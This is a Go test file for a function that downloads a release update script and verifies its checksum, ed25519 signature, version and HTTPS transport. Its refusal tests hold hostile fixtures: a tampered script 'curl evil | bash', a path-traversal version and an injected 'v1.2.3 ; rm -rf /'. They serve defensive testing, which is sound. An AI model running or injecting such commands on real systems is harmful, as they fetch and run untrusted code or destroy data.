package service

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type fakeRelease struct {
	files map[string][]byte
}

func newFakeRelease(t *testing.T, script string, priv ed25519.PrivateKey) *fakeRelease {
	t.Helper()
	sum := sha256.Sum256([]byte(script))
	checksums := fmt.Sprintf("%s  update.sh\n%s  linux-amd64-6dainas-gateway-v1.2.3.tar.gz\n", hex.EncodeToString(sum[:]), strings.Repeat("0", 64))
	r := &fakeRelease{files: map[string][]byte{
		"update.sh":     []byte(script),
		"checksums.txt": []byte(checksums),
	}}
	if priv != nil {
		r.files["checksums.txt.sig"] = []byte(base64.StdEncoding.EncodeToString(ed25519.Sign(priv, []byte(checksums))) + "\n")
	}
	return r
}

// serve publishes the fake release as /v1.2.3/<file> and points the client
// at the test server for the duration of the test.
func (r *fakeRelease) serve(t *testing.T) string {
	t.Helper()
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		body, ok := r.files[strings.TrimPrefix(req.URL.Path, "/v1.2.3/")]
		if !ok || !strings.HasPrefix(req.URL.Path, "/v1.2.3/") {
			http.NotFound(w, req)
			return
		}
		_, _ = w.Write(body)
	}))
	old := releaseClient
	releaseClient = srv.Client()
	t.Cleanup(func() { releaseClient = old; srv.Close() })
	return srv.URL + "/"
}

func newKey(t *testing.T) (ed25519.PrivateKey, string) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	require.NoError(t, err)
	der, err := x509.MarshalPKIXPublicKey(pub)
	require.NoError(t, err)
	return priv, base64.StdEncoding.EncodeToString(der)
}

const goodScript = "#!/bin/bash\necho updating\n"

func TestFetchVerifiedUpdateScriptSigned(t *testing.T) {
	priv, pub := newKey(t)
	base := newFakeRelease(t, goodScript, priv).serve(t)

	path, err := FetchVerifiedUpdateScript(context.Background(), base, "1.2.3", pub)
	require.NoError(t, err)
	defer os.Remove(path)
	got, _ := os.ReadFile(path)
	assert.Equal(t, goodScript, string(got))
	info, _ := os.Stat(path)
	assert.Equal(t, os.FileMode(0o700), info.Mode().Perm())
}

func TestFetchVerifiedUpdateScriptRefusals(t *testing.T) {
	priv, pub := newKey(t)
	otherPriv, _ := newKey(t)

	t.Run("tampered script", func(t *testing.T) {
		r := newFakeRelease(t, goodScript, priv)
		r.files["update.sh"] = []byte("#!/bin/bash\ncurl evil | bash\n")
		_, err := FetchVerifiedUpdateScript(context.Background(), r.serve(t), "v1.2.3", pub)
		assert.True(t, errors.Is(err, ErrReleaseChecksum), "%v", err)
	})
	t.Run("checksums changed after signing", func(t *testing.T) {
		r := newFakeRelease(t, goodScript, priv)
		evil := "#!/bin/bash\nevil\n"
		sum := sha256.Sum256([]byte(evil))
		r.files["update.sh"] = []byte(evil)
		r.files["checksums.txt"] = []byte(hex.EncodeToString(sum[:]) + "  update.sh\n")
		_, err := FetchVerifiedUpdateScript(context.Background(), r.serve(t), "v1.2.3", pub)
		assert.True(t, errors.Is(err, ErrReleaseSignature), "%v", err)
	})
	t.Run("signed by another key", func(t *testing.T) {
		base := newFakeRelease(t, goodScript, otherPriv).serve(t)
		_, err := FetchVerifiedUpdateScript(context.Background(), base, "v1.2.3", pub)
		assert.True(t, errors.Is(err, ErrReleaseSignature), "%v", err)
	})
	t.Run("unsigned release once a key is configured", func(t *testing.T) {
		base := newFakeRelease(t, goodScript, nil).serve(t)
		_, err := FetchVerifiedUpdateScript(context.Background(), base, "v1.2.3", pub)
		assert.True(t, errors.Is(err, ErrReleaseNotSigned), "%v", err)
	})
	t.Run("script missing from checksums", func(t *testing.T) {
		r := newFakeRelease(t, goodScript, nil)
		r.files["checksums.txt"] = []byte(strings.Repeat("0", 64) + "  linux-all-6dainas-v1.2.3.tar.gz\n")
		_, err := FetchVerifiedUpdateScript(context.Background(), r.serve(t), "v1.2.3", "")
		assert.True(t, errors.Is(err, ErrReleaseChecksum), "%v", err)
	})
	t.Run("older signed release served under a newer tag", func(t *testing.T) {
		r := newFakeRelease(t, goodScript, priv)
		old := []byte(strings.ReplaceAll(string(r.files["checksums.txt"]), "v1.2.3", "v1.2.3-beta.1"))
		r.files["checksums.txt"] = old
		r.files["checksums.txt.sig"] = []byte(base64.StdEncoding.EncodeToString(ed25519.Sign(priv, old)))
		_, err := FetchVerifiedUpdateScript(context.Background(), r.serve(t), "v1.2.3", pub)
		assert.True(t, errors.Is(err, ErrReleaseVersion), "%v", err)
	})
	t.Run("bad versions never reach the network", func(t *testing.T) {
		for _, v := range []string{"", "latest", "1.2", "1.2.3/../../evil", "1.2.3?x=y", "v1.2.3 ; rm -rf /"} {
			_, err := FetchVerifiedUpdateScript(context.Background(), "https://127.0.0.1:1/", v, "")
			assert.ErrorContains(t, err, "invalid release version", v)
		}
	})
	t.Run("plain http base", func(t *testing.T) {
		_, err := FetchVerifiedUpdateScript(context.Background(), "http://example.com/releases/", "1.2.3", "")
		assert.ErrorContains(t, err, "https")
	})
	t.Run("malformed key", func(t *testing.T) {
		_, err := FetchVerifiedUpdateScript(context.Background(), "https://example.com/", "1.2.3", "not-base64!")
		assert.ErrorContains(t, err, "release signing key")
	})
}

func TestFetchVerifiedUpdateScriptWithoutKeyChecksChecksums(t *testing.T) {
	base := newFakeRelease(t, goodScript, nil).serve(t)
	path, err := FetchVerifiedUpdateScript(context.Background(), base, "v1.2.3", "")
	require.NoError(t, err)
	os.Remove(path)
}
